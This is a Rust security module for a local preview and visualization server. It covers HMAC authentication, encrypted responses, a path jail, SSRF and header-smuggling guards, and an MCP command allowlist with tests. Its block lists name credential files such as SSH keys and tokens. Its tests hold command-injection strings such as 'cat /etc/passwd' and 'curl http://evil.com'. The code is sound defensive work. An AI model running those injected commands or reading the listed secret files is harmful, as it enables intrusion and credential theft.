use crate::crypto::{
    aes256_gcm_encrypt, base64_encode, ct_eq, hex_decode, hex_encode, hmac_sha256, random_bytes,
    sha256,
};
use std::collections::HashMap;
use std::path::{Component, Path, PathBuf};
use std::sync::Mutex;
use std::time::{SystemTime, UNIX_EPOCH};

/// Maximum clock skew allowed for HMAC-authenticated requests (seconds).
const MAX_CLOCK_SKEW_SECS: i64 = 30;
/// Maximum entries kept in the anti-replay nonce cache (also acts as a 30s rate limit).
const MAX_NONCE_CACHE: usize = 2048;

/// Holds ephemeral in-memory session keys for AES-256-GCM encryption & HMAC-SHA256 authentication.
/// Keys are generated fresh from `/dev/urandom` on every server start, NEVER written to disk,
/// and volatile-zeroized in memory when dropped.
pub struct SecurityContext {
    pub enc_key: [u8; 32],
    pub mac_key: [u8; 32],
    seen_nonces: Mutex<HashMap<String, i64>>,
}

impl Drop for SecurityContext {
    fn drop(&mut self) {
        for b in self.enc_key.iter_mut() {
            unsafe {
                std::ptr::write_volatile(b, 0);
            }
        }
        for b in self.mac_key.iter_mut() {
            unsafe {
                std::ptr::write_volatile(b, 0);
            }
        }
        std::sync::atomic::compiler_fence(std::sync::atomic::Ordering::SeqCst);
    }
}

impl SecurityContext {
    pub fn new() -> Result<Self, String> {
        let enc_key = random_bytes::<32>()?;
        let mac_key = random_bytes::<32>()?;
        Ok(Self {
            enc_key,
            mac_key,
            seen_nonces: Mutex::new(HashMap::new()),
        })
    }

    pub fn enc_key_hex(&self) -> String {
        hex_encode(&self.enc_key)
    }

    pub fn mac_key_hex(&self) -> String {
        hex_encode(&self.mac_key)
    }

    /// Verifies HMAC-SHA256 request authentication with anti-replay timestamp & nonce checks.
    /// Returns the verified request nonce on success so the encrypted response AAD can bind 1:1 to it.
    ///
    /// Canonical string signed by client:
    /// `METHOD + "\n" + PATH + "\n" + TIMESTAMP + "\n" + NONCE + "\n" + HEX(SHA256(BODY))`
    pub fn verify_hmac_request(
        &self,
        method: &str,
        path: &str,
        headers: &[(String, String)],
        body: &[u8],
    ) -> Result<String, &'static str> {
        let ts_str = find_single_header(headers, "x-agv-timestamp")?;
        let nonce = find_single_header(headers, "x-agv-nonce")?;
        let sig_hex = find_single_header(headers, "x-agv-signature")?;

        if nonce.len() < 16 || nonce.len() > 128 {
            return Err("Invalid nonce length");
        }
        // Strict charset prevents AAD delimiter ('|') injection
        if !nonce
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
        {
            return Err("Invalid nonce characters");
        }

        let ts: i64 = ts_str.parse().map_err(|_| "Invalid timestamp")?;
        let now = now_secs();
        if (now - ts).abs() > MAX_CLOCK_SKEW_SECS {
            return Err("Request timestamp expired (anti-replay)");
        }

        let provided_sig = hex_decode(sig_hex).ok_or("Malformed signature hex")?;
        if provided_sig.len() != 32 {
            return Err("Invalid signature length");
        }

        let body_hash = hex_encode(&sha256(body));
        let canonical = format!("{}\n{}\n{}\n{}\n{}", method, path, ts_str, nonce, body_hash);
        let expected_sig = hmac_sha256(&self.mac_key, canonical.as_bytes());

        if !ct_eq(&expected_sig, &provided_sig) {
            return Err("Invalid HMAC-SHA256 signature");
        }

        // Anti-replay nonce check & sliding-window rate limit
        let mut cache = self.seen_nonces.lock().unwrap();
        if cache.contains_key(nonce) {
            return Err("Replay attack detected (duplicate nonce)");
        }
        if cache.len() >= MAX_NONCE_CACHE {
            cache.retain(|_, &mut t| (now - t).abs() <= MAX_CLOCK_SKEW_SECS);
            if cache.len() >= MAX_NONCE_CACHE {
                return Err("Rate limit exceeded");
            }
        }
        cache.insert(nonce.to_string(), ts);
        Ok(nonce.to_string())
    }

    /// Encrypts a JSON payload using AES-256-GCM with a fresh 96-bit CSPRNG nonce and request-bound AAD.
    /// Binding `method`, `path`, and `req_nonce` into AAD prevents encrypted response replay/swapping.
    pub fn encrypt_json_envelope(
        &self,
        method: &str,
        path: &str,
        req_nonce: &str,
        plaintext_json: &str,
    ) -> Result<String, String> {
        let iv = random_bytes::<12>()?;
        let ts = now_secs();
        let aad = format!("agv-viz-v1|{}|{}|{}|{}", method, path, req_nonce, ts);
        let (ct, tag) =
            aes256_gcm_encrypt(&self.enc_key, &iv, aad.as_bytes(), plaintext_json.as_bytes());

        Ok(format!(
            "{{\"v\":1,\"alg\":\"AES-256-GCM\",\"iv\":\"{}\",\"ct\":\"{}\",\"tag\":\"{}\",\"ts\":{}}}",
            hex_encode(&iv),
            base64_encode(&ct),
            hex_encode(&tag),
            ts
        ))
    }
}

/// Ensures a security-critical header appears AT MOST / EXACTLY once (prevents header smuggling).
fn find_single_header<'a>(
    headers: &'a [(String, String)],
    name: &str,
) -> Result<&'a str, &'static str> {
    let mut matches = headers
        .iter()
        .filter(|(k, _)| k.eq_ignore_ascii_case(name))
        .map(|(_, v)| v.as_str());
    let first = matches.next().ok_or("Missing required security header")?;
    if matches.next().is_some() {
        return Err("Duplicate security header rejected");
    }
    Ok(first)
}

fn find_optional_single_header<'a>(
    headers: &'a [(String, String)],
    name: &str,
) -> Result<Option<&'a str>, &'static str> {
    let mut matches = headers
        .iter()
        .filter(|(k, _)| k.eq_ignore_ascii_case(name))
        .map(|(_, v)| v.as_str());
    let Some(first) = matches.next() else {
        return Ok(None);
    };
    if matches.next().is_some() {
        return Err("Duplicate header rejected");
    }
    Ok(Some(first))
}

fn now_secs() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0)
}

// ============================================================================
// Zero-Trust Path Jail & Anti-Conversation-Exfiltration Guards
// ============================================================================

/// Segments and system paths that `agv-viz` must NEVER read, serve, watch, or target.
const BLOCKED_PATH_SEGMENTS: &[&str] = &[
    ".gemini",
    ".agents",
    ".agent",
    "_agents",
    "_agent",
    ".ssh",
    ".gnupg",
    ".aws",
    ".kube",
    ".docker",
    ".cargo",
    ".npm",
    ".config",
    ".git",
    ".hg",
    ".svn",
    "transcript.jsonl",
    "transcript_full.jsonl",
    ".system_generated",
    ".bash_history",
    ".zsh_history",
    ".python_history",
    ".node_repl_history",
    ".bashrc",
    ".bash_logout",
    ".zshrc",
    ".profile",
    ".gitconfig",
    ".git-credentials",
    ".netrc",
    ".npmrc",
    ".pypirc",
    "id_rsa",
    "id_ed25519",
    "id_ecdsa",
    "id_dsa",
    "authorized_keys",
    "known_hosts",
    "credentials.json",
    "secrets.json",
    "secrets.yaml",
    "secrets.yml",
];

const BLOCKED_SECRET_EXTENSIONS: &[&str] = &[
    "pem", "key", "p12", "pfx", "kdbx", "sqlite", "sqlite3", "db", "jks", "keystore",
];

const BLOCKED_ABS_PREFIXES: &[&str] = &[
    "/opt/antigravity/tokens",
    "/etc",
    "/proc",
    "/sys",
    "/dev",
    "/root",
    "/var/run",
    "/boot",
];

/// Broad parent directories that must never be used directly as `--project` root
/// (prevents scanning across all user folders or entire filesystems).
const BLOCKED_BROAD_ROOTS: &[&str] = &[
    "/", "/home", "/tmp", "/var", "/var/tmp", "/usr", "/opt", "/bin", "/sbin", "/lib", "/lib64",
];

/// Returns true if the path touches any sensitive Antigravity conversation, token, key, DB, or OS secret.
pub fn is_sensitive_path(path: &Path) -> bool {
    let lossy = path.to_string_lossy();
    for prefix in BLOCKED_ABS_PREFIXES {
        if lossy == *prefix || lossy.starts_with(&format!("{}/", prefix)) {
            return true;
        }
    }
    for comp in path.components() {
        if let Component::Normal(os) = comp {
            let name = os.to_string_lossy();
            let lower = name.to_ascii_lowercase();
            if BLOCKED_PATH_SEGMENTS.iter().any(|&b| lower == b) {
                return true;
            }
            if lower.starts_with(".env")
                && !matches!(
                    lower.as_str(),
                    ".env.example" | ".env.sample" | ".env.template"
                )
            {
                return true;
            }
            if lower.starts_with("service-account") && lower.ends_with(".json") {
                return true;
            }
        }
    }
    if let Some(ext) = path.extension().and_then(|e| e.to_str()) {
        let ext_lower = ext.to_ascii_lowercase();
        if BLOCKED_SECRET_EXTENSIONS.iter().any(|&b| ext_lower == b) {
            return true;
        }
    }
    false
}

/// Validates that the target `--project` directory is safe, specific, and does not point to sensitive data.
pub fn validate_project_dir(dir: &Path) -> Result<PathBuf, String> {
    let canonical = std::fs::canonicalize(dir)
        .map_err(|e| format!("Invalid project directory '{}': {}", dir.display(), e))?;
    if !canonical.is_dir() {
        return Err(format!(
            "Project path '{}' is not a directory",
            canonical.display()
        ));
    }
    let lossy = canonical.to_string_lossy();
    if BLOCKED_BROAD_ROOTS.iter().any(|&r| lossy == r) {
        return Err(format!(
            "SECURITY BLOCK: Refusing to use broad system directory '{}' as project root",
            canonical.display()
        ));
    }
    if let Ok(home) = std::env::var("HOME") {
        if let Ok(canon_home) = std::fs::canonicalize(&home) {
            if canonical == canon_home {
                return Err(format!(
                    "SECURITY BLOCK: Refusing to target entire HOME directory '{}'; specify a project subdirectory",
                    canonical.display()
                ));
            }
        }
    }
    if is_sensitive_path(&canonical) {
        return Err(format!(
            "SECURITY BLOCK: Refusing to operate on sensitive directory '{}'",
            canonical.display()
        ));
    }
    Ok(canonical)
}

/// Safely resolves a candidate file path under `canonical_root`, blocking symlink escapes,
/// path traversal (`..`), and any sensitive/secret files.
pub fn safe_resolve_under_root(canonical_root: &Path, candidate: &Path) -> Option<PathBuf> {
    let resolved = std::fs::canonicalize(candidate).ok()?;
    if !resolved.is_file() {
        return None;
    }
    if !resolved.starts_with(canonical_root) {
        return None;
    }
    if is_sensitive_path(&resolved) {
        return None;
    }
    Some(resolved)
}

/// When serving static preview from a raw project root (no dedicated `dist/` or `build/`),
/// block backend/server source files so `/preview/` only exposes genuine web assets.
pub fn is_allowed_raw_root_web_file(path: &Path) -> bool {
    let Some(name) = path.file_name().and_then(|n| n.to_str()) else {
        return false;
    };
    let lower_name = name.to_ascii_lowercase();
    if matches!(
        lower_name.as_str(),
        "cargo.toml"
            | "cargo.lock"
            | "package.json"
            | "package-lock.json"
            | "pnpm-lock.yaml"
            | "yarn.lock"
            | "tsconfig.json"
            | "go.mod"
            | "go.sum"
            | "cmakelists.txt"
            | "makefile"
            | "dockerfile"
            | "pyproject.toml"
            | "requirements.txt"
            | "composer.json"
            | "pom.xml"
            | "build.zig"
    ) {
        return false;
    }
    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .unwrap_or("")
        .to_ascii_lowercase();
    !matches!(
        ext.as_str(),
        "rs" | "go" | "py" | "php" | "rb" | "java" | "kt" | "cs" | "c" | "cpp" | "cc" | "h"
            | "hpp" | "zig" | "sh" | "bash" | "toml" | "lock" | "sql"
    )
}

/// Validates HTTP/1.1 `Host` header strictly:
/// - Must appear EXACTLY ONCE (prevents missing-Host bypass & duplicate-Host request smuggling).
/// - Must match `localhost` or `127.0.0.1` (with or without `port`).
pub fn is_allowed_host_header(headers: &[(String, String)], port: u16) -> bool {
    let Ok(host) = find_single_header(headers, "host") else {
        return false;
    };
    let h = host.trim().to_ascii_lowercase();
    let allowed = [
        format!("localhost:{}", port),
        format!("127.0.0.1:{}", port),
        "localhost".to_string(),
        "127.0.0.1".to_string(),
    ];
    allowed.iter().any(|a| a == &h)
}

/// Protects `GET /` (which embeds ephemeral session keys in HTML) from being scraped via
/// same-origin `fetch('/')` or `XMLHttpRequest` by untrusted scripts running inside `/preview/`.
/// Browser Fetch spec forbids JavaScript from spoofing `Sec-Fetch-*` or `Referer` headers.
pub fn is_allowed_dashboard_navigation(headers: &[(String, String)]) -> bool {
    let Ok(dest_opt) = find_optional_single_header(headers, "sec-fetch-dest") else {
        return false;
    };
    if let Some(dest) = dest_opt {
        let d = dest.trim().to_ascii_lowercase();
        // `fetch()` / `XHR` always sends `Sec-Fetch-Dest: empty`; iframes send `iframe`
        if d != "document" {
            return false;
        }
    }

    let Ok(mode_opt) = find_optional_single_header(headers, "sec-fetch-mode") else {
        return false;
    };
    if let Some(mode) = mode_opt {
        let m = mode.trim().to_ascii_lowercase();
        if m != "navigate" {
            return false;
        }
    }

    let Ok(site_opt) = find_optional_single_header(headers, "sec-fetch-site") else {
        return false;
    };
    if let Some(site) = site_opt {
        let s = site.trim().to_ascii_lowercase();
        if s == "cross-site" {
            return false;
        }
    }

    if let Ok(Some(referer)) = find_optional_single_header(headers, "referer") {
        let ref_lower = referer.to_ascii_lowercase();
        if ref_lower.contains("/preview") {
            return false;
        }
    }

    true
}

/// Validates HTTP header token/value characters to prevent CRLF injection when proxying.
pub fn is_valid_http_header(key: &str, val: &str) -> bool {
    if key.is_empty() || val.bytes().any(|b| b == b'\r' || b == b'\n' || b == 0) {
        return false;
    }
    key.bytes().all(|b| {
        b.is_ascii_alphanumeric()
            || matches!(
                b,
                b'!' | b'#' | b'$' | b'%' | b'&' | b'\'' | b'*' | b'+' | b'-' | b'.' | b'^'
                    | b'_' | b'`' | b'|' | b'~'
            )
    })
}

/// Strictly enforces loopback-only proxy targets to prevent SSRF (blocks cloud metadata & external hosts).
pub fn is_safe_loopback_target(host_port: &str) -> bool {
    let Some((host, port_str)) = host_port.rsplit_once(':') else {
        return false;
    };
    let Ok(port) = port_str.parse::<u16>() else {
        return false;
    };
    if port < 1024 {
        return false;
    }
    matches!(host, "127.0.0.1" | "localhost")
}

/// Strict structural validator for MCP-supplied compiler commands.
/// Blocks shell chaining, subshells, redirections, arbitrary code-eval flags, and sensitive paths.
pub fn is_safe_mcp_command(cmd: &str) -> Result<(), &'static str> {
    let trimmed = cmd.trim();
    if trimmed.is_empty() || trimmed.len() > 512 {
        return Err("SECURITY BLOCK: Invalid command length");
    }

    // 1. Reject ALL shell chaining, subshell, expansion, and redirection metacharacters
    if trimmed.bytes().any(|b| {
        matches!(
            b,
            b';' | b'|' | b'&' | b'`' | b'$' | b'>' | b'<' | b'\\' | b'\n' | b'\r' | 0
                | b'(' | b')' | b'{' | b'}'
        )
    }) {
        return Err("SECURITY BLOCK: Shell metacharacters/chaining are forbidden in MCP commands");
    }

    let tokens: Vec<&str> = trimmed.split_whitespace().collect();
    if tokens.is_empty() {
        return Err("SECURITY BLOCK: Empty command");
    }

    // 2. Strict compiler executable allowlist
    let allowed_bins = [
        "cargo", "rustc", "npm", "npx", "pnpm", "yarn", "bun", "tsc", "vite", "go", "python3",
        "cmake", "make", "gcc", "g++", "clang", "clang++", "javac", "mvn", "gradle", "./gradlew",
        "zig", "dotnet", "dart", "flutter", "php",
    ];
    let bin = tokens[0];
    if !allowed_bins.contains(&bin) {
        return Err("SECURITY BLOCK: Executable is not in the approved compiler allowlist");
    }

    // 3. Block arbitrary inline code evaluation / arbitrary script execution subcommands
    for tok in &tokens[1..] {
        let lower = tok.to_ascii_lowercase();
        if matches!(
            lower.as_str(),
            "-c" | "-e" | "--eval" | "-p" | "--print" | "-r" | "--require" | "--import" | "exec"
        ) {
            return Err("SECURITY BLOCK: Inline code evaluation flags are forbidden");
        }
        if lower.contains("..") || is_sensitive_path(Path::new(tok)) {
            return Err("SECURITY BLOCK: Command argument references restricted or parent path");
        }
    }

    // Python is only allowed to run `-m compileall` or `-m py_compile` via MCP
    if bin == "python3" {
        if tokens.get(1).copied() != Some("-m")
            || !matches!(tokens.get(2).copied(), Some("compileall" | "py_compile"))
        {
            return Err("SECURITY BLOCK: python3 MCP command restricted to -m compileall / py_compile");
        }
    }

    // PHP is only allowed in syntax-lint mode (`php -l`)
    if bin == "php" && tokens.get(1).copied() != Some("-l") {
        return Err("SECURITY BLOCK: php MCP command restricted to syntax check (php -l)");
    }

    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_sensitive_paths_blocked() {
        assert!(is_sensitive_path(Path::new(
            "/home/antigravity/.gemini/jetski/brain/foo/transcript.jsonl"
        )));
        assert!(is_sensitive_path(Path::new(
            "/opt/antigravity/tokens/github/access_token"
        )));
        assert!(is_sensitive_path(Path::new("/home/antigravity/app/.env")));
        assert!(is_sensitive_path(Path::new("/home/antigravity/app/.env.local")));
        assert!(is_sensitive_path(Path::new("/home/antigravity/app/server.key")));
        assert!(is_sensitive_path(Path::new("/home/antigravity/app/users.sqlite3")));
        assert!(is_sensitive_path(Path::new("/home/antigravity/app/.agents/skills/compile/SKILL.md")));
        assert!(!is_sensitive_path(Path::new(
            "/home/antigravity/app/.env.example"
        )));
        assert!(!is_sensitive_path(Path::new(
            "/home/antigravity/app/src/main.rs"
        )));
    }

    #[test]
    fn test_ssrf_loopback_guard() {
        assert!(is_safe_loopback_target("127.0.0.1:3001"));
        assert!(is_safe_loopback_target("localhost:8080"));
        assert!(!is_safe_loopback_target("169.254.169.254:80"));
        assert!(!is_safe_loopback_target("10.0.0.1:3001"));
        assert!(!is_safe_loopback_target("example.com:443"));
        assert!(!is_safe_loopback_target("127.0.0.1:22"));
    }

    #[test]
    fn test_host_header_smuggling_and_missing_host() {
        // Missing Host must fail
        assert!(!is_allowed_host_header(&[], 4747));
        // Valid single Host passes
        assert!(is_allowed_host_header(
            &[("Host".to_string(), "localhost:4747".to_string())],
            4747
        ));
        // Duplicate Host headers (smuggling) must fail
        assert!(!is_allowed_host_header(
            &[
                ("Host".to_string(), "localhost:4747".to_string()),
                ("Host".to_string(), "evil.com".to_string()),
            ],
            4747
        ));
    }

    #[test]
    fn test_preview_xss_cannot_scrape_dashboard_keys() {
        // Normal browser navigation passes
        assert!(is_allowed_dashboard_navigation(&[
            ("Sec-Fetch-Dest".to_string(), "document".to_string()),
            ("Sec-Fetch-Mode".to_string(), "navigate".to_string()),
            ("Sec-Fetch-Site".to_string(), "none".to_string()),
        ]));
        // Same-origin fetch('/') from /preview/ sends Sec-Fetch-Dest: empty -> BLOCKED!
        assert!(!is_allowed_dashboard_navigation(&[
            ("Sec-Fetch-Dest".to_string(), "empty".to_string()),
            ("Sec-Fetch-Mode".to_string(), "cors".to_string()),
            ("Sec-Fetch-Site".to_string(), "same-origin".to_string()),
        ]));
        // Navigation/request with Referer from /preview/ -> BLOCKED!
        assert!(!is_allowed_dashboard_navigation(&[(
            "Referer".to_string(),
            "http://localhost:4747/preview/index.html".to_string()
        )]));
    }

    #[test]
    fn test_strict_mcp_command_allowlist() {
        assert!(is_safe_mcp_command("cargo check --message-format=json").is_ok());
        assert!(is_safe_mcp_command("npm run build").is_ok());
        assert!(is_safe_mcp_command("python3 -m compileall -q .").is_ok());

        // Chaining / subshell / redirection bypass attempts must all fail
        assert!(is_safe_mcp_command("cargo check; cat /etc/passwd").is_err());
        assert!(is_safe_mcp_command("npm run build && curl http://evil.com").is_err());
        assert!(is_safe_mcp_command("cargo check $(whoami)").is_err());
        // Interpreter inline eval bypass attempts must fail
        assert!(is_safe_mcp_command("python3 -c import_os").is_err());
        assert!(is_safe_mcp_command("node -e process.exit()").is_err());
        assert!(is_safe_mcp_command("php -r system('id');").is_err());
        // Parent / sensitive path traversal must fail
        assert!(is_safe_mcp_command("rustc ../secret.rs").is_err());
    }

    #[test]
    fn test_hmac_auth_and_anti_replay() {
        let ctx = SecurityContext::new().unwrap();
        let ts = now_secs().to_string();
        let nonce = "a1b2c3d4e5f60708192a3b4c5d6e7f80";
        let body = b"";
        let body_hash = hex_encode(&sha256(body));
        let canonical = format!("GET\n/__agv/state\n{}\n{}\n{}", ts, nonce, body_hash);
        let sig = hex_encode(&hmac_sha256(&ctx.mac_key, canonical.as_bytes()));

        let headers = vec![
            ("X-AGV-Timestamp".to_string(), ts),
            ("X-AGV-Nonce".to_string(), nonce.to_string()),
            ("X-AGV-Signature".to_string(), sig),
        ];

        let verified_nonce = ctx
            .verify_hmac_request("GET", "/__agv/state", &headers, body)
            .unwrap();
        assert_eq!(verified_nonce, nonce);
        // Replay with identical nonce must be rejected!
        assert!(ctx
            .verify_hmac_request("GET", "/__agv/state", &headers, body)
            .is_err());
    }
}
